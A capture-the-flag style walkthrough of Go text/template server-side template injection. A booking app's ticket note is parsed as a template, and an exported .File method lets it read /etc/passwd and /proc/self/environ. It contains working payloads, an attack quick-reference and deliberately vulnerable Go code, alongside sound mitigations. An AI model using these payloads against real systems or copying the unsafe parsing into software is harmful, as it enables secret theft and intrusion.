# Go `text/template` SSTI → Arbitrary File Read

## The Core Idea

Server-side template injection (SSTI) occurs when an application treats **user-controlled text as a template program** instead of treating it as ordinary data.

In this case, the application accepted notes attached to a flight ticket. The note appeared harmless on the normal trip-management page, but the PDF-generation endpoint parsed the note with Go's `text/template` package. That turned the note into executable template input.

The important distinction is:

```text
Safe design:
    fixed template + user note as data

Vulnerable design:
    user note parsed as the template itself
```

The vulnerable design allowed template expressions such as:

```gotemplate
{{ "SSTI_PROBE" }}
```

The most important discovery was that the template root object exposed a method named `File`:

```gotemplate
{{.File `/proc/self/environ`}}
```

That method read an arbitrary file on the server and returned its contents to the rendered PDF. Reading the process environment exposed secrets used by later parts of the application, including the QR-code signing key and the n8n API key.

The complete vulnerability chain for this stage was:

```text
User-controlled ticket note
        |
        v
Parsed as a Go template during PDF generation
        |
        v
Exported methods and fields reachable from the template root
        |
        v
.File reads an attacker-selected path
        |
        v
File contents returned in the generated PDF
```

> **Transferable principle:** template syntax is code. A value is only safe when it remains a value throughout the rendering pipeline. Escaping the value after parsing is too late.

---

## Prerequisites Checklist

- [ ] An account can be created or authenticated.
- [ ] The application allows a user to create or edit ticket notes.
- [ ] A ticket can be generated or downloaded after saving a note.
- [ ] The note reaches a server-side template renderer.
- [ ] The renderer uses Go `text/template` or a compatible template engine.
- [ ] The template root exposes useful fields or methods.
- [ ] The rendered output can be downloaded or otherwise observed.

For this target, the relevant application flow was:

```text
/sign-up
/sign-in
/search/results
/schedules/{schedule_id}
/book/start
/book/{pnr}/passengers
/book/{pnr}/payment
/book/{pnr}/confirmation
/trips/{pnr}
```

A completed booking was required before the ticket-note functionality became useful. A saved payment card was also required to complete the booking flow.

---

## Background — What SSTI Means

### Templates are small programs

A template engine combines a fixed document with dynamic values. For example, a safe Go template might be:

```gotemplate
<h1>Ticket for {{.User.Name}}</h1>
<p>Note: {{.Note}}</p>
```

The application supplies a data object, and the template engine substitutes the fields into the document.

The intended data flow is:

```text
trusted template source + untrusted values -> rendered document
```

An SSTI vulnerability changes the flow to:

```text
untrusted value -> template parser -> executable template
```

If the attacker controls the template source, they may be able to:

- access fields on the template root;
- call exported methods;
- invoke registered template functions;
- read files or environment variables if the application exposes such helpers;
- trigger network requests or commands if the application exposes dangerous methods.

The exact impact depends on the template engine and the objects available to the template.

### Go `text/template` syntax

Go's `text/template` package uses `{{ ... }}` actions. Some basic examples are:

```gotemplate
{{ "hello" }}                <!-- prints hello -->
{{ print "hello" }}          <!-- calls a built-in function -->
{{ .User.Name }}              <!-- reads a field from the root object -->
{{ .Request.Host }}           <!-- traverses nested fields -->
{{ .Request.UserAgent }}      <!-- calls an exported method if available -->
```

The leading dot means the current template root. If the root is a pointer to a Go struct, exported fields and exported methods may be available to the template.

That last point was decisive on this target. The root object was not just a data record. It exposed a file-reading method.

---

## Step 1 — Map the Application Flow

The target exposed an nginx reverse proxy in front of a Go Echo application:

```text
22/tcp  OpenSSH
80/tcp  nginx -> HTB Airways Booking
```

The response headers identified the framework:

```text
Server: nginx
X-Powered-By: Echo
```

After registration and login, the useful booking flow was:

```text
/search/results
    -> /schedules/{schedule_id}
    -> /book/start
    -> /book/{pnr}/passengers
    -> /book/{pnr}/payment
    -> /book/{pnr}/confirmation
    -> /trips/{pnr}
```

The trip page exposed a ticket-note feature:

```text
POST /tickets/{pnr}/notes
```

The generated ticket could then be downloaded with:

```text
GET /tickets/{pnr}/download
```

A useful way to think about this is that there were two separate rendering paths:

```text
Trip-management page  -> displays the note as ordinary escaped HTML
PDF download          -> renders the note through a Go template
```

Testing only the first path would miss the vulnerability.

![Ticket notes input](../Pasted image 20261107131732.png)

![Ticket PDF output](../Pasted image 20261107131801.png)

> **Lesson:** always trace where an input is stored and where it is later consumed. A value can be inert in one endpoint and executable in another.

---

## Step 2 — Submit a Harmless Template Probe

Start with a non-destructive expression whose output is obvious:

```gotemplate
{{ "SSTI_PROBE_7x" }}
```

Submit it as the ticket note, then download the ticket PDF.

The normal trip page displayed the expression literally and HTML-escaped it. That result alone was not enough to rule out SSTI because the web page and PDF used different rendering paths.

The downloaded PDF contained:

```text
SSTI_PROBE_7x
```

The template delimiters were absent, proving that the PDF renderer evaluated the expression.

### Why the first test is useful

This probe has several advantages:

- It does not access the filesystem.
- It does not depend on a particular template context.
- It clearly distinguishes evaluation from literal display.
- It can be used repeatedly without changing application state in a dangerous way.

A good first probe should answer only one question:

```text
Is my input being parsed as a template?
```

Do not begin with a complex payload. First establish that the sink is real.

---

## Step 3 — Identify the Template Engine

The observed behavior matched Go's `text/template` package. Additional harmless expressions confirmed the engine's behavior:

```gotemplate
{{ print "PRINT_PROBE" }}
{{ printf "%s" "PRINTF_PROBE" }}
{{ index "abcdef" 1 }}
{{ slice "abcdef" 1 3 }}
{{ and true "AND_PROBE" }}
{{ or false "OR_PROBE" }}
{{ not false }}
```

Go `text/template` has several recognizable properties:

- actions are delimited by `{{` and `}}`;
- fields are accessed through dot notation;
- methods must be exported to be callable;
- function names must be registered in the template's function map or provided by the engine;
- execution and parse errors can be handled by the application in different ways.

The target's renderer caught template errors and returned the original note when evaluation failed. That behavior mattered during enumeration because an invalid expression did not produce a partial result.

For example, an invalid function such as:

```gotemplate
{{ definitelynotafunc }}
```

caused the complete note to be returned literally. A valid expression such as:

```gotemplate
{{ "MARK" }}{{ .Request.Host }}
```

rendered as:

```text
MARK10.129.137.191
```

This gave a reliable way to distinguish valid expressions from expressions that only looked promising.

> **Important:** a raw fallback can hide useful errors. If an expression returns the original input, that may mean the expression failed to parse or execute, not that SSTI is absent.

---

## Step 4 — Enumerate the Template Root

Once template evaluation was confirmed, the next question was:

```text
What object is represented by the root dot (`.`)?
```

The target's root context was:

```text
*handlers.notesCtx
```

It exposed two exported fields:

```text
.Request  -> *http.Request
.User     -> *models.User
```

The user object contained application data such as:

```text
ID
Name
Email
Phone
PasswordHash
LoyaltyPoints
CreatedAt
UpdatedAt
```

The request object exposed normal HTTP request fields and methods, including values such as:

```gotemplate
{{ .Request.Host }}
{{ .Request.UserAgent }}
{{ .Request.URL }}
{{ .Request.Header.Get "Host" }}
```

The key discovery was that the root context also exposed an exported method:

```text
.File(path string)
```

This method was not found by probing global function names. Searches for names such as these failed:

```text
env
getenv
readFile
readfile
include
cat
shell
exec
system
```

The correct syntax used the method through the root object:

```gotemplate
{{.File `/etc/hostname`}}
```

This distinction is important:

```gotemplate
{{ readFile `/etc/hostname` }}  <!-- global function lookup -->
{{.File `/etc/hostname`}}       <!-- method lookup on the root object -->
```

The first requires a registered function named `readFile`. The second asks the template engine to call the exported `File` method on the current root object.

### Why exported methods matter in Go templates

Go templates use reflection to resolve fields and methods. An exported method can be called when:

- the method name begins with an uppercase letter;
- the method is available on the value or its pointer receiver;
- the argument types can be supplied by the template;
- the method result is compatible with template execution.

A context type like this is therefore dangerous:

```go
type notesCtx struct {
    Request *http.Request
    User    *models.User
}

func (c *notesCtx) File(path string) string {
    data, err := os.ReadFile(path)
    if err != nil {
        return err.Error()
    }
    return string(data)
}
```

Even though the struct itself is unexported, the method `File` is exported and reachable from the template root.

---

## Step 5 — Confirm Arbitrary File Read

Use a harmless, non-secret file first:

```gotemplate
{{.File `/etc/hostname`}}
```

Download the ticket and verify that the hostname appears in the PDF.

Then confirm that the method can read a standard system file:

```gotemplate
{{.File `/etc/passwd`}}
```

The presence of account entries in the PDF confirms that the path is controlled by the template input and that the method is not restricted to a fixed file.

At this stage, the vulnerability should be described precisely as:

```text
User-controlled Go template expression -> exported arbitrary file-read method
```

Avoid jumping directly to the most sensitive target. Testing progressively helps separate:

1. template parsing;
2. method resolution;
3. method argument handling;
4. file access;
5. output disclosure.

If a test fails, this sequence tells you which layer to investigate.

---

## Step 6 — Read the Process Environment

The process environment was the high-value file on this target:

```gotemplate
{{.File `/proc/self/environ`}}
```

The result was rendered into the downloaded PDF. The environment included application secrets, including:

```text
TICKET_VALIDATION_TOKEN=<redacted>
N8N_API_KEY=<redacted>
```

It also showed useful execution context:

```text
USER=www-data
HOME=/var/www
```

### Why `/proc/self/environ` works

On Linux, `/proc` exposes process information through a virtual filesystem. The path:

```text
/proc/self/environ
```

refers to the environment of the process opening the file. Since the Go application opened it, the result was the environment of the web application process.

Environment variables often contain:

- database credentials;
- signing keys;
- API tokens;
- cloud credentials;
- service connection strings;
- deployment secrets.

The file is NUL-separated rather than newline-separated. Depending on the PDF renderer, the values may appear concatenated or split across lines. The relevant values can still be identified by searching the extracted PDF text.

A native PDF generated by the application stored text in `Tj` operations. One way to inspect the visible text was:

```bash
strings ticket.pdf | sed -E 's/.*Td \((.*)\)Tj ET/\1/'
```

The exact extraction command depends on the PDF implementation. The important point is that the file-read result was not merely returned in an HTTP error; it was placed into a downloadable document.

> **Impact boundary:** the SSTI itself already provides arbitrary file disclosure. Reading the environment turns that disclosure into credential compromise when secrets are stored there.

---

## Step 7 — Understand the Rendering Error Behavior

The application handled both parse and execution errors by falling back to the original note. This behavior explains several confusing results during testing.

For example:

```gotemplate
BEFORE_{{ index .User 99 }}_AFTER
```

can produce the raw input if the expression causes an execution error. The renderer does not necessarily return the successfully rendered prefix. It returns the complete note instead.

A useful fingerprint was:

```gotemplate
{{"MARK"}}{{ candidate }}
```

Interpretation:

```text
MARK + candidate output  -> expression parsed and executed
original template text   -> parse or execution error
```

Known-good example:

```gotemplate
{{"MARK"}}{{ .Request.Host }}
```

Expected result:

```text
MARK10.129.137.191
```

Known-bad example:

```gotemplate
{{"MARK"}}{{ definitelynotafunc }}
```

Expected result:

```text
{{"MARK"}}{{ definitelynotafunc }}
```

This is a useful general testing technique for template engines that hide errors or return fallback content.

---

## Step 8 — A Minimal Local Reproduction

The vulnerability can be reproduced safely without a target by creating a local Go program that intentionally mirrors the unsafe design. Use a harmless file such as `/tmp/template-demo.txt`, not a real secret.

Create the test file:

```bash
printf 'local SSTI demonstration\n' > /tmp/template-demo.txt
```

Create `vulnerable.go`:

```go
package main

import (
    "bytes"
    "fmt"
    "os"
    "text/template"
)

type NotesContext struct {
    Note string
}

// File intentionally demonstrates the vulnerable design.
func (c *NotesContext) File(path string) string {
    data, err := os.ReadFile(path)
    if err != nil {
        return fmt.Sprintf("read error: %v", err)
    }
    return string(data)
}

func renderUserNote(note string) (string, error) {
    // Vulnerability: user input is parsed as the template source.
    tmpl, err := template.New("note").Parse(note)
    if err != nil {
        return "", err
    }

    var out bytes.Buffer
    err = tmpl.Execute(&out, &NotesContext{})
    if err != nil {
        return "", err
    }
    return out.String(), nil
}

func main() {
    payload := `{{.File "/tmp/template-demo.txt"}}`
    rendered, err := renderUserNote(payload)
    if err != nil {
        panic(err)
    }
    fmt.Print(rendered)
}
```

Run it:

```bash
go run vulnerable.go
```

Expected output:

```text
local SSTI demonstration
```

The program is vulnerable because `note` is passed directly to:

```go
template.New("note").Parse(note)
```

The attacker controls the template source and can call the exported `File` method on the root context.

### Demonstrating a harmless field lookup

The same program can expose a normal field:

```go
type NotesContext struct {
    User string
}
```

and render:

```gotemplate
User: {{.User}}
```

The important distinction is not whether a field is sensitive. The distinction is whether the attacker controls the template source or only the value inserted into a fixed template.

---

## Why the Safe Version Is Different

A secure implementation keeps the template source fixed and passes the note as data:

```go
package main

import (
    "bytes"
    "fmt"
    "text/template"
)

type TicketView struct {
    User string
    Note string
}

const ticketTemplate = `User: {{.User}}
Note: {{.Note}}
`

func renderSafe(note string) (string, error) {
    tmpl, err := template.New("ticket").Parse(ticketTemplate)
    if err != nil {
        return "", err
    }

    var out bytes.Buffer
    err = tmpl.Execute(&out, TicketView{
        User: "demo-user",
        Note: note,
    })
    if err != nil {
        return "", err
    }
    return out.String(), nil
}

func main() {
    rendered, err := renderSafe(`{{.File "/tmp/template-demo.txt"}}`)
    if err != nil {
        panic(err)
    }
    fmt.Print(rendered)
}
```

The note is now data. The output contains the literal characters:

```text
{{.File "/tmp/template-demo.txt"}}
```

The attacker cannot call methods because the note is never parsed as a template.

### `html/template` does not fix this design error

Switching from `text/template` to `html/template` can improve output escaping for HTML contexts, but it does not make attacker-controlled template source safe. This remains dangerous:

```go
template.New("note").Parse(userInput)
```

The fix is to stop parsing `userInput` as the template. Output escaping and template-source trust solve different problems.

---

## Why This Works — The Conditions

| Condition | Why it matters |
|-----------|----------------|
| The attacker controls text passed to the template parser | turns a value into executable template source |
| The input is rendered after submission | provides a second-stage execution point |
| The template engine permits field or method access | exposes the application context |
| The root context contains a dangerous method | turns template evaluation into file access |
| The rendered result is observable | allows the attacker to recover file contents |
| Sensitive files are readable by the application process | turns file read into useful disclosure |

Remove any one of these and the outcome changes:

- Fixed template source → the note remains data.
- No dangerous methods or functions → SSTI may expose only low-value fields.
- No output channel → blind SSTI may still be dangerous, but confirmation is harder.
- Restricted file access → arbitrary file disclosure is prevented.
- No secrets in readable files → the vulnerability may not immediately lead to account takeover.

The vulnerability was especially serious because all conditions were present at once.

---

## Common Dead Ends and What They Teach

### Testing only the trip page

The trip page showed the note literally. That did not prove the note was safe because the PDF endpoint used a different rendering path.

**Lesson:** trace every sink that consumes stored input.

### Searching only for global functions

Probing `readFile`, `cat`, or `env` as bare names failed because those functions were not registered.

**Lesson:** in Go templates, inspect the root object and test exported methods using dot notation.

### Assuming parse errors imply no SSTI

The application returned the original note on errors. An invalid payload therefore looked unevaluated.

**Lesson:** establish a known-good expression and compare the exact output behavior.

### Trying HTML or image-based file inclusion

The PDF was generated natively by Go rather than by rendering HTML in a browser. HTML tags such as an image pointing at `file:///proc/self/environ` were printed as text and did not read files.

**Lesson:** identify the output engine before choosing an exploitation technique. A native PDF writer is not an HTML browser.

### Assuming the JWT contained the needed secret

The session token did not contain the QR HMAC secret. The useful values were in the process environment.

**Lesson:** enumerate all reachable data sources instead of assuming a familiar token contains every credential.

---

## Detection and Defensive Mitigations

### Never parse user input as a template

The primary fix is architectural:

```go
// Unsafe
userTemplate, err := template.New("note").Parse(note)
```

Use a fixed template instead:

```go
// Safe pattern
fixed, err := template.New("ticket").Parse(ticketTemplate)
fixed.Execute(writer, TicketView{Note: note})
```

The user-controlled note must be a field in the data object, not the template source.

### Do not expose filesystem methods to templates

Avoid putting methods such as these on template context objects:

```text
File
ReadFile
Exec
Shell
Fetch
Request
```

If a template genuinely needs limited file content, expose a fixed, narrow value or an allowlisted lookup rather than a method accepting an arbitrary path.

### Enforce an allowlist if file access is unavoidable

A safe file helper must not accept arbitrary paths. It should:

1. accept a logical identifier rather than a raw path;
2. map that identifier to a fixed file;
3. resolve the canonical path;
4. verify that it stays within an intended directory;
5. reject symlinks and path traversal where appropriate;
6. enforce size and content limits.

Example pattern:

```go
var allowedFiles = map[string]string{
    "terms": "/srv/app/static/terms.txt",
}

func readAllowed(name string) (string, error) {
    path, ok := allowedFiles[name]
    if !ok {
        return "", fmt.Errorf("file not allowed")
    }
    data, err := os.ReadFile(path)
    return string(data), err
}
```

Even then, exposing the helper to user-controlled template source is usually unnecessary.

### Keep secrets out of the process environment when possible

Environment variables are convenient, but they can become visible through:

- `/proc/<pid>/environ`;
- crash reports;
- debug endpoints;
- process listings in some configurations;
- child processes;
- template or file-read vulnerabilities.

Use a secret manager or protected file with restrictive permissions. The application should still be prevented from disclosing secrets through a template context.

### Run the application with least privilege

The application ran as `www-data`. That limited the immediate account but did not prevent access to the secrets it needed. A service account should have only the files and network permissions required for normal operation.

Least privilege reduces impact, but it does not replace fixing the template injection.

### Return generic rendering errors

Do not return raw template errors, stack traces, or the original source in a way that helps an attacker fingerprint execution behavior. Log details server-side and return a generic failure to the client.

### Monitor for probes

Potential indicators include notes containing template delimiters:

```text
{{
}}
```

and attempts to access:

```text
/proc/self/environ
/etc/passwd
/etc/shadow
```

Monitor both the note-submission endpoint and the PDF-generation endpoint. The malicious input may be stored during one request and executed later during another.

---

## Quick Reference

```text
# 1. Find a stored text field that is later rendered
POST /tickets/{pnr}/notes
GET  /tickets/{pnr}/download

# 2. Confirm template evaluation
{{ "SSTI_PROBE" }}

# 3. Identify Go-template behavior
{{ print "PROBE" }}
{{ printf "%s" "PROBE" }}

# 4. Test root-object access
{{ .Request.Host }}

# 5. Test the exported file method
{{.File `/etc/hostname`}}

# 6. Confirm arbitrary file read
{{.File `/etc/passwd`}}

# 7. Read the application environment
{{.File `/proc/self/environ`}}
```

Keep the final target-specific secrets redacted in notes and screenshots.

---

## Core Takeaways

1. SSTI means attacker-controlled text is parsed as a template program.
2. A value can be safe in one endpoint and executable in another.
3. Go templates can reach exported fields and methods through the root object.
4. The dangerous primitive here was a root-context method, `.File`, not a global `readFile` function.
5. `/proc/self/environ` is a high-value file because applications often place secrets there.
6. A raw fallback on template errors can make valid SSTI look like literal display.
7. A native PDF renderer does not imply HTML or browser behavior.
8. The durable fix is to keep template source trusted and pass user input only as data.
9. Removing dangerous context methods reduces impact, but it does not justify parsing user input as a template.
10. Secret management and least privilege limit blast radius; they do not replace fixing the injection.
